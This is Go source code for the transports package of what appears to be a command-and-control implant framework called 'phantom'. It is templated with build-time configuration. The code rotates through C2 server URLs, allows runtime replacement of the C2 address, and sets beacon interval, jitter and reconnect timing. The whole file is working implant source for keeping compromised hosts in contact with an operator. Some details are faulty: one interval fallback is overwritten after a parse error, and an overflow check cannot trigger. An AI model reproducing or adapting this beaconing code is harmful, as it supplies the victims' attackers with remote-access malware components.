package transports


import (
	"log"

	"net/url"
	"strconv"
	"time"

	"github.com/cryptdefender3232/phantom/implant/phantom/util"
)

const (
	strategyRandom       = "r"
	strategyRandomDomain = "rd"
	strategySequential   = "s"
)

var (
	dynamicC2URI = ""
)

func SetC2URI(uri string) {
	dynamicC2URI = uri
}

func GetC2URI() string {
	return dynamicC2URI
}

func C2Generator(abort <-chan struct{}, temporaryC2 ...string) <-chan *url.URL {
	log.Printf("Starting c2 url generator ({{.Config.ConnectionStrategy}}) ...")

	c2Servers := []func() string{}
	if len(temporaryC2) > 0 {
		for _, c2 := range temporaryC2 {
			c2 := c2
			c2Servers = append(c2Servers, func() string {
				return c2
			})
		}
	} else {
		c2Servers = append(c2Servers, func() string {
			return "{{$value.URL}}"
		})
	}

	generator := make(chan *url.URL)
	go func() {
		defer close(generator)
		c2Counter := uint(0)
		for {
			var next string
			switch "{{.Config.ConnectionStrategy}}" {
			case strategyRandom:
				next = c2Servers[util.Intn(len(c2Servers))]()
			case strategyRandomDomain:
				next = c2Servers[util.Intn(len(c2Servers))]()
				next = randomCCDomain(c2Servers, next)
			case strategySequential:
				next = c2Servers[c2Counter%uint(len(c2Servers))]()
			default:
				next = c2Servers[c2Counter%uint(len(c2Servers))]()
			}

			if dynamic := GetC2URI(); dynamic != "" {
				next = dynamic
			}

			c2Counter++
			if ^uint(0) < c2Counter {
				panic("counter overflow")
			}
			uri, err := url.Parse(next)
			if err != nil {
				log.Printf("Failed to parse C2 url (%s): %s", next, err)
				continue
			}

			log.Printf("Yield c2 uri = '%s'", uri)

			select {
			case generator <- uri:
			case <-abort:
				return
			}
		}
	}()
	log.Printf("Return generator: %#v", generator)
	return generator
}

func randomCCDomain(ccServers []func() string, next string) string {
	uri, err := url.Parse(next)
	if err != nil {
		return next
	}
	pool := []func() string{}
	protocol := uri.Scheme
	for _, cc := range ccServers {
		uri, err := url.Parse(cc())
		if err != nil {
			continue
		}
		if uri.Scheme == protocol {
			pool = append(pool, cc)
		}
	}
	return pool[util.Intn(len(pool))]()
}

var (
	reconnectInterval = time.Duration(0)

	jitter   = time.Duration(0)
	interval = time.Duration(0)
)

func GetReconnectInterval() time.Duration {
	if reconnectInterval == time.Duration(0) {
		reconnect, err := strconv.ParseInt(`{{.Config.ReconnectInterval}}`, 10, 64)
		if err != nil {
			reconnectInterval = 60 * time.Second
		} else {
			reconnectInterval = time.Duration(reconnect)
		}
	}
	return reconnectInterval
}

func SetReconnectInterval(interval int64) {
	reconnectInterval = time.Duration(interval)
}

func GetJitter() int64 {
	if jitter == time.Duration(0) {
		configJitter, err := strconv.ParseInt(`{{.Config.BeaconJitter}}`, 10, 64)
		jitter = time.Duration(configJitter)
		if err != nil {
			jitter = time.Duration(30 * time.Second)
		}
	}
	return int64(jitter)
}

func SetJitter(newJitter int64) {
	jitter = time.Duration(newJitter)
}


func GetInterval() int64 {
	if interval == time.Duration(0) {
		configInterval, err := strconv.ParseInt(`{{.Config.BeaconInterval}}`, 10, 64)
		if err != nil {
			interval = time.Duration(30 * time.Second)
		}
		interval = time.Duration(configInterval)
	}
	return int64(interval)
}

func SetInterval(newInterval int64) {
	interval = time.Duration(newInterval)
}


func GetMaxConnectionErrors() int {
	maxConnectionErrors, err := strconv.Atoi(`{{.Config.MaxConnectionErrors}}`)
	if err != nil {
		return 1000
	}
	return maxConnectionErrors
}
